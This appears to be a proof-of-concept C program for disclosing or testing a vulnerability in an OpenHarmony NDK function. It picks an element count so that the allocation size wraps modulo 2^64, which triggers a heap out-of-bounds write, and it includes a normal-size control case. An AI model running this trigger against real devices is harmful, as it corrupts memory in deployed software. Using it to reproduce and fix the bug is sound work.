/* Malformed-input client for OH_AbilityResourceInfo_Create (CWE-190 -> CWE-787).
 *
 * Defect, in OH's own source:
 *   interfaces/kits/native/bundle/src/ability_resource_info.cpp:151-157
 *     OH_NativeBundle_AbilityResourceInfo* p =
 *         malloc(elementSize * sizeof(OH_NativeBundle_AbilityResourceInfo));
 *     ResetResourceInfo(p, elementSize);      // writes elementSize elements
 *
 * elementSize is a public NDK parameter guarded only against 0. Pick a value
 * where the product wraps modulo 2^64 to something smaller than one element and
 * the allocation succeeds while ResetResourceInfo immediately writes past it.
 *
 * Usage: ./poc_resinfo <create|destroy>
 *   create  : calls OH_AbilityResourceInfo_Create with a wrapping elementSize
 *   destroy : control — calls it with a normal size (1)
 *
 * The element size is obtained from OH_NativeBundle_GetSize(), so no struct
 * layout is hardcoded here.
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "ability_resource_info.h"

int main(int argc, char **argv)
{
    if (argc != 2 || (strcmp(argv[1], "create") && strcmp(argv[1], "destroy"))) {
        fprintf(stderr, "usage: %s create|destroy\n", argv[0]);
        return 2;
    }

    size_t elem = (size_t)OH_NativeBundle_GetSize();
    if (elem == 0) {
        fprintf(stderr, "GetSize returned 0\n");
        return 3;
    }

    size_t count;
    if (!strcmp(argv[1], "create")) {
        /* floor(2^64 / elem) + 1：乘积回绕到不足一个元素 */
        count = (SIZE_MAX / elem) + 1;
    } else {
        count = 1;   /* 对照：正常规模 */
    }

    printf("case=resinfo_%s elemSize=%zu count=%zu (count*elem mod 2^64 = %zu)\n",
           argv[1], elem, count, (size_t)(count * elem));
    fflush(stdout);

    OH_NativeBundle_AbilityResourceInfo *p = OH_AbilityResourceInfo_Create(count);
    printf("case=resinfo_%s returned %p\n", argv[1], (void *)p);
    return 0;
}
